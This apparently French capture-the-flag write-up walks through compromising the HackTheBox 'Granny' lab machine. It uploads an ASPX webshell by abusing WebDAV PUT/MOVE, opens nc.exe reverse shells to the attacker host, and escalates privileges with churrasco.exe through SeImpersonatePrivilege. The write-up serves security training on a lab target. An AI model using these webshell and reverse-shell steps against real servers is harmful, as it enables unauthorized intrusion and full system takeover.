---
description: >-
  Granny HackTheBox Easy Windows machine writeup covering abusing PUT & MOVE Methods - Uploading Aspx WebShell, Microsoft IIS 6.0 - WebDAV 'ScStoragePathFromUrl' Remote Buffer Overflow [RCE], and Token Kidnapping - Churrasco [privilege escalation], with practical commands, foothold analysis, and privilege escalation notes.
icon: windows
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Granny HackTheBox Writeup
{% embed url="https://app.hackthebox.com/machines/14" %}

{% hint style="warning" %}
**Skills:**

* Abusing PUT & MOVE Methods - Uploading Aspx WebShell
* Microsoft IIS 6.0 - WebDAV 'ScStoragePathFromUrl' Remote Buffer Overflow \[RCE]
* Token Kidnapping - Churrasco \[Privilege Escalation]
{% endhint %}

## Reconnaissance

**Création de l'espace de travail :**

Nous établirons notre espace de travail en créant trois dossiers pour stocker les contenus importants, les exploits et les résultats de la reconnaissance à l'aide de Nmap.

<figure><img src="../../../.gitbook/assets/image (872).png" alt="" width="563"><figcaption></figcaption></figure>

**Vérification de la Connectivité VPN**

Vérification de la connexion VPN pour assurer une communication stable avec la machine cible.

<figure><img src="../../../.gitbook/assets/image (873).png" alt="" width="563"><figcaption></figcaption></figure>

**Recherche des ports ouverts avec Nmap :**

```bash
nmap -p- --open -sS -n -Pn -vvv --min-rate 5000 10.10.10.15 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/image (874).png" alt=""><figcaption></figcaption></figure>

**Scan de la version des ports avec Nmap :**

Utilisation de Nmap pour scanner la version des ports et extraction des informations dans le fichier "targeted" :

```bash
nmap -sCV -p80 10.10.10.15 -oN targeted
```

<figure><img src="../../../.gitbook/assets/image (875).png" alt=""><figcaption></figcaption></figure>

### Port 80 - HTTP

<figure><img src="../../../.gitbook/assets/image (876).png" alt=""><figcaption></figcaption></figure>

## Vulnerability webDAV

Le port 80 est ouvert, et le serveur supporte WebDAV. Cela nous permet potentiellement de téléverser des fichiers via la méthode PUT et de les renommer avec MOVE.

<figure><img src="../../../.gitbook/assets/image (877).png" alt=""><figcaption></figcaption></figure>

Créez un fichier de test :

```bash
echo "this is a test" > test.txt
```

Connectez-vous au serveur avec l’outil **cadaver** :

```bash
cadaver 10.10.10.15
```

Essayez d’uploader le fichier avec la commande PUT :

<figure><img src="../../../.gitbook/assets/image (879).png" alt=""><figcaption></figcaption></figure>

* Résultat : Succès.

<figure><img src="../../../.gitbook/assets/image (878).png" alt="" width="563"><figcaption></figcaption></figure>

### **Upload d’une WebShell**

Copiez une WebShell ASPX préexistante :

```bash
cp /usr/share/davtest/backdoors/aspx_cmd.aspx .
```

Essayez de l’uploader directement :

```powershell
put aspx_cmd.aspx
```

Résultat : Échec (le serveur bloque les fichiers avec l’extension .aspx).

<figure><img src="../../../.gitbook/assets/image (880).png" alt="" width="563"><figcaption></figcaption></figure>

Changez l’extension en **.txt** :

```bash
mv aspx_cmd.aspx cmd.txt
```

Réessayez l’upload:

```powershell
PUT cmd.txt
```

* Résultat : Succès.

<figure><img src="../../../.gitbook/assets/image (882).png" alt="" width="563"><figcaption></figcaption></figure>

#### Renommez le fichier avec MOVE pour rétablir l’extension :

```powershell
move cmd.txt cmd.aspx
```

<figure><img src="../../../.gitbook/assets/image (883).png" alt=""><figcaption></figcaption></figure>

Accédez à la WebShell via le navigateur :

<figure><img src="../../../.gitbook/assets/image (884).png" alt=""><figcaption></figcaption></figure>

### **Reverse Shell via la WebShell :**

Placez un exécutable Netcat dans le répertoire courant :

```bash
cp /usr/share/SecLists/Web-Shells/FuzzDB/nc.exe .
```

Lancez un serveur SMB pour partager le fichier :

```bash
smbserver.py smbFolder $(pwd) -smb2support
```

Mettez votre machine en écoute sur le port 443 :

```bash
sudo rlwrap nc -nvlp 443
```

Exécutez la commande de reverse shell depuis la WebShell :

```bash
\\10.10.14.30\smbFolder\nc.exe -e cmd 10.10.14.30 443
```

<figure><img src="../../../.gitbook/assets/image (885).png" alt=""><figcaption></figcaption></figure>

## **Privilege Escalation :**

### Explotation du Kernel - Windows Server 2003

À l'aide de la commande `systeminfo`, nous constatons que l'équipement est très ancien (Windows Server 2003) :

```bash
systeminfo
```

<figure><img src="../../../.gitbook/assets/image (2658).png" alt=""><figcaption></figcaption></figure>

Nous avons également le privilège `SeImpersonatePrivilege`, ce qui nous permet de tenter une élévation de privilèges.

<figure><img src="../../../.gitbook/assets/image (2662).png" alt=""><figcaption></figcaption></figure>

Pour contourner cette limitation, nous allons utiliser l'outil **churrasco.exe**.

{% embed url="https://github.com/Re4son/Churrasco/raw/master/churrasco.exe" %}

**Transfert de fichier Windows (SMB)**

> Nous utilisons **smbserver.py** pour partager un répertoire contenant le fichier exploit 40627.exe Ce fichier est ensuite copié sur la machine cible.

```bash
smbserver.py share $(pwd) -smb2support
```

Depuis la machine cible, nous copions le fichier malveillant à l'aide de la commande SMB :

```bash
copy \\10.10.14.30\share\churrasco.exe churrasco.exe
```

Nous pouvons alors exécuter n'importe quelle commande avec ce binaire, par exemple :

```powershell
.\churrasco.exe "whoami"
```

<figure><img src="../../../.gitbook/assets/image (2663).png" alt="" width="563"><figcaption></figcaption></figure>

**Établir une reverse shell**

Pour établir une reverse shell, nous écoutons sur le port 443 :

```bash
sudo rlwrap nc -nvlp 443
```

Nous créons à nouveau un serveur SMB avec **nc.exe** :

```bash
smbserver.py share $(pwd) -smb2support
```

Enfin, nous exécutons la reverse shell avec la commande suivante :

```bash
.\churrasco.exe "\\10.10.14.30\share\nc.exe -e cmd 10.10.14.30 443"
```

<figure><img src="../../../.gitbook/assets/image (2664).png" alt=""><figcaption></figcaption></figure>

### Flag root.txt :)

<figure><img src="../../../.gitbook/assets/image (2665).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (2666).png" alt="" width="521"><figcaption></figcaption></figure>
